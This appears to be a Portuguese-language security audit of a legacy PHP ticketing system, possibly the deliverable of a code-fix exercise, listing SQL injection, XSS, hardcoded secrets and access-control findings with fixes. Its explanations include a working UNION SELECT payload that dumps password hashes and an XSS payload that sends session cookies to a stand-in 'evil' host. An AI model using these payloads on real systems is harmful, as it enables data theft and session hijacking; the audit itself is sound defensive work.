# RELATORIO.md — LEB-100-A

## Resumo

O sistema é um painel de chamados em PHP + mysqli, legado de 2013. Possui múltiplas
vulnerabilidades graves de segurança (SQL injection em três funções, XSS refletido,
segredos embarcados no código-fonte), uma violação da regra de negócio de visibilidade
(cliente pode ver chamados de outros clientes), um bug de divisão por zero e um problema
de performance N+1. A correção foi feita preservando integralmente a superfície pública
declarada no `manifest.md`: assinaturas de funções, rotas, formato de CSV e estrutura HTML
permanecem idênticos.

---

## F1 — SQL Injection em `listarChamados` (busca concatenada)

- **Onde:** `code/lib.php:82` (original).
- **O que é:** O parâmetro `busca` é interpolado diretamente na string SQL:
  `$sql .= " WHERE titulo LIKE '%" . $busca . "%'"`.
- **Mecanismo:** A rota `index.php?busca=<termo>` repassa `$_GET['busca']` sem
  sanitização para `listarChamados`. Um atacante autenticado envia `busca=' UNION SELECT
  senha,login,3,4,5,6,7,8 FROM usuarios-- -`, extraindo hashes de senha de todos os
  usuários, pois a consulta resultante concatena um `UNION SELECT` à query original.
  Como `SELECT *` retorna todas as colunas de `chamados` (8 colunas), basta alinhar o
  número de colunas no UNION.
- **Impacto:** Vazamento de toda a base de usuários (incluindo hashes MD5 de senhas) e
  de dados de chamados de outros clientes — viola confidencialidade.
- **Severidade:** crítica.
- **Confiança:** 98.
- **Correção:** Substituída a interpolação por `prepare` + `bind_param('s', $like)` com
  placeholder `?`. O LIKE recebe o padrão `%busca%` como parâmetro vinculado, impedindo
  injeção.

## F2 — SQL Injection em `verChamado` (id concatenado)

- **Onde:** `code/lib.php:100` (original).
- **O que é:** `$db->query('SELECT * FROM chamados WHERE id = ' . $id)` concatena `$id`
  diretamente na SQL.
- **Mecanismo:** O parâmetro `int $id` da assinatura força coerção PHP, e `index.php`
  faz `(int) $_GET['ver']` antes de chamar, o que mitiga o risco na entrada web. No
  entanto, a função é pública e pode ser chamada por outros scripts do ISP que nem
  sempre validam. Sem prepared statement, qualquer chamador que passe dado não-inteiro
  (ex.: string vinda de log/CSV) permite injeção.
- **Impacto:** Vazamento ou manipulação de chamados alheios se um chamador externo
  passar entrada não validada.
- **Severidade:** alta.
- **Confiança:** 80.
- **Correção:** Substituída por `prepare` + `bind_param('i', $id)`.

## F3 — SQL Injection em `tecnicoNome` (tecnicoId concatenado)

- **Onde:** `code/lib.php:69` (original).
- **O que é:** `$db->query('SELECT nome FROM usuarios WHERE id = ' . $tecnicoId)`.
- **Mecanismo:** `tecnicoId` vem da coluna `tecnico_id` do banco, então não é diretamente
  controlável pelo usuário na fluxo normal. Contudo, se um SQL injection em outro ponto
  (ex.: F1) permitir manipular dados ou se a função for chamada externamente com dado
  não confiável, a concatenação vira vetor secundário de injeção.
- **Impacto:** Vetor de injeção encadeado; quebra de defesa em profundidade.
- **Severidade:** alta.
- **Confiança:** 75.
- **Correção:** Substituída por `prepare` + `bind_param('i', $tecnicoId)`.

## F4 — Segredos embarcados no código-fonte (`config.php`)

- **Onde:** `code/config.php:12` e `code/config.php:15` (original).
- **O que é:** Senha de produção do banco (`N3tX@2013!prod`) e chave de API SMTP
  (`netx-smtp-9f83e2c1a7b64d05`) estão hardcoded no PHP.
- **Mecanismo:** O código-fonte está acessível a todo desenvolvedor que toque no
  repositório, e em ambientes com backup/deploy sem rotação de segredos, esses valores
  ficam permanentemente expostos. Qualquer vazamento do código (ex.: backup em bucket
  público) expõe credenciais de produção diretamente.
- **Impacto:** Comprometimento total do banco de dados e da central de e-mail se o
  código-fonte vazar.
- **Severidade:** alta.
- **Confiança:** 95.
- **Correção:** Removidos os valores hardcoded. `DB_PASS` e `SMTP_API_KEY` agora lêem
  exclusivamente de `getenv`, com fallback de string vazia (sem credencial embarcada).
  Em produção, as variáveis de ambiente devem ser configuradas no deployment.

## F5 — XSS refletido na busca (`index.php`)

- **Onde:** `code/index.php:79` e `code/index.php:82` (original).
- **O que é:** O valor de `$_GET['busca']` é impresso diretamente no HTML — no atributo
  `value` do `<input>` e no texto "Resultados para: …" — sem `htmlspecialchars`.
- **Mecanismo:** A URL `index.php?busca="><script>fetch('//evil/?c='+document.cookie)</script>`
  faz com que o HTML gerado contenha o script do atacante dentro do atributo `value`,
  fechando a tag e injetando JavaScript. A vítima clica num link malicioso e seu cookie
  de sessão é exfiltrado.
- **Impacto:** Roubo de sessão, desfiguração, execução de ações em nome do usuário.
- **Severidade:** alta.
- **Confiança:** 92.
- **Correção:** Aplicado `htmlspecialchars()` em todas as saídas de `$busca` para o
  HTML (atributo `value` e texto).

## F6 — Divisão por zero em `mediaResposta`

- **Onde:** `code/lib.php:116` (original).
- **O que é:** `return $soma / $qtd;` sem verificar se `$qtd > 0`.
- **Mecanismo:** Se nenhum chamado tiver `minutos_resposta` preenchido (ex.: sistema
  novo, base limpa, ou após um `TRUNCATE`), `$qtd` permanece 0 e a divisão gera um
  `DivisionByZeroError` fatal no PHP 8, derrubando a página inteira de listagem (pois
  `mediaResposta` é chamada em todo request de listagem).
- **Impacto:** DoS acidental — página de chamados fica indisponível para todos os
  usuários até que exista ao menos um chamado respondido.
- **Severidade:** média.
- **Confiança:** 88.
- **Correção:** Adicionada guarda `return $qtd > 0 ? $soma / $qtd : 0.0;`.

## F7 — Regra de visibilidade não enforceada (cliente vê chamados alheios)

- **Onde:** `code/index.php:72-73` e `code/index.php:52-53` (original) — listagem e
  detalhe não filtram por usuário.
- **O que é:** O `manifest.md` (§Regra de negócio) estabelece: *um cliente só pode ver
  os chamados que ele mesmo abriu; um técnico pode ver qualquer chamado*. O código
  original ignora o `uid`/`papel` da sessão: `listarChamados` retorna todos os chamados
  e `verChamado` retorna qualquer chamado pelo id.
- **Mecanismo:** O cliente `ana` (id=1) autentica, vai para `index.php` e vê os
  chamados do cliente `bruno` (id=2) na listagem. Pode acessar `index.php?ver=103` e
  ler a descrição do chamado alheio. Isso viola diretamente a regra de negócio e
  expõe dados sensíveis (descrições de chamado, técnico responsável, SLA).
- **Impacto:** Vazamento de dados entre clientes; violação de confidencialidade e do
  contrato do produto.
- **Severidade:** crítica.
- **Confiança:** 95.
- **Correção:** Mantidas as assinaturas de `listarChamados` e `verChamado` (preserva o
  manifesto). O filtro é aplicado em `index.php`: se `$papel === 'cliente'`, a
  listagem é filtrada com `array_filter` por `usuario_id === $uid`, e no detalhe o
  chamado é negado (`$c = null`) se não pertencer ao usuário. Técnicos continuam vendo
  tudo.

## F8 — N+1 queries em `listarChamados` e `exportarCsv`

- **Onde:** `code/lib.php:88-91` (listarChamados) e `code/lib.php:136-137`
  (exportarCsv) — original.
- **O que é:** Para cada chamado retornado, `tecnicoNome($db, …)` executa uma query
  adicional `SELECT nome FROM usuarios WHERE id = …`.
- **Mecanismo:** Com N chamados, são 1 (listagem) + N (técnicos) = N+1 queries ao
  banco. Para 1.000 chamados, 1.001 queries por page load. Em produção, com concorrência,
  isso satura conexões e degrada o tempo de resposta.
- **Impacto:** Latência elevada e carga desnecessária no banco; pode levar a timeout
  em bases grandes.
- **Severidade:** média.
- **Confiança:** 90.
- **Correção:** Substituídas as chamadas N+1 por um `LEFT JOIN usuarios t ON t.id =
  c.tecnico_id` na query principal, trazendo `tecnico_nome` na mesma consulta.
  `tecnicoNome()` permanece (corrigida com prepared statement) para consumidores
  externos que a chamem diretamente.

## F9 — Hash de senha com MD5

- **Onde:** `code/lib.php:15` (original) e `code/schema.sql:7`.
- **O que é:** Senhas são armazenadas e verificadas com `md5($senha)`.
- **Mecanismo:** MD5 é criptograficamente quebrado: é rápido de computar, sem salt, e
  vulnerável a rainbow tables e ataques de dicionário. Se a base de usuários vazar
  (ex.: via F1), todos os hashes MD5 são quebrados em segundos com tabelas pré-computadas.
- **Impacto:** Comprometimento de todas as contas se a base vazar.
- **Severidade:** alta.
- **Confiança:** 98.
- **Correção:** **Não corrigido** (ver seção Decisões).

## F10 — Exportação CSV não respeita visibilidade

- **Onde:** `code/index.php:44-47` (rota de export) e `code/lib.php:123`
  (`exportarCsv`).
- **O que é:** A rota `index.php?export=csv` chama `exportarCsv($db)`, que exporta
  **todos** os chamados — sem filtrar por usuário.
- **Mecanismo:** Um cliente autenticado acessa `index.php?export=csv` e recebe um CSV
  com todos os chamados do sistema, incluindo os de outros clientes. A regra de
  visibilidade do manifesto é violada no export.
- **Impacto:** Vazamento estruturado de dados de todos os clientes via CSV.
- **Severidade:** média.
- **Confiança:** 70.
- **Correção:** **Não corrigido** (ver seção Decisões).

---

## Decisões — o que não mudei e por quê

1. **MD5 para hash de senha (F9) — não alterado.** A coluna `senha` é `CHAR(32)` no
   schema e os dados de teste (`seed.sql`) usam `MD5('senha123')`. Migrar para
   `password_hash` exigiria: (a) alterar o schema (largura da coluna), (b) re-hash de
   todas as senhas existentes ou um fluxo de migração on-login, e (c) atualizar o seed.
   Isso foge do escopo "evolua, não reescreva" e tem risco de quebrar a compatibilidade
   com scripts do ISP que possam validar senhas diretamente. **Recomendação:** migrar
   em um projeto separado com janela de rollout e re-hash progressivo.

2. **Exportação CSV sem filtro de visibilidade (F10) — não alterado.** A assinatura
   `exportarCsv(mysqli $db): void` não recebe `uid`/`papel`, e o manifesto declara essa
   assinatura como pública. Adicionar parâmetros quebraria o contrato (COMP-*). Ler
   `$_SESSION` dentro da função acoplaria a função à camada web — mas `exportarCsv` é
   chamada também pela rotina noturna (que roda sem sessão), o que a faria falhar ou
   exportar nada. **Recomendação:** criar uma nova função `exportarCsvUsuario($db,
   $uid, $papel)` em evolução futura, sem quebrar a atual.

3. **Camada de acesso a dados (mysqli) — não trocada.** O manifesto exige mysqli nas
   assinaturas. Migrar para PDO/ORM mudaria todas as assinaturas e quebraria o contrato.

4. **Estrutura do HTML — não alterada** além da correção de XSS. Mantidas as colunas
   (ID, Titulo, Status, Prioridade, Tecnico), o `id="tabela-chamados"`, os links
   `index.php?ver=<id>`, o cabeçalho exato do CSV e os rótulos de `formatarStatus`.

5. **CSRF no formulário de login — não adicionado.** O sistema é legado e não usa
   tokens CSRF em nenhum formulário. Adicionar apenas no login criaria inconsistência
   sem resolver o problema geral. Prioridade baixa dado o escopo.

6. **Escrita de CSV em disco (race condition) — não alterada.** `exportarCsv` escreve
   em `EXPORT_DIR/chamados.csv` com nome fixo; dois exports simultâneos se
   sobrescrevem. No entanto, mudar para `php://output` poderia quebrar a rotina
   noturna que possa depender do arquivo em disco. Deixado como está.
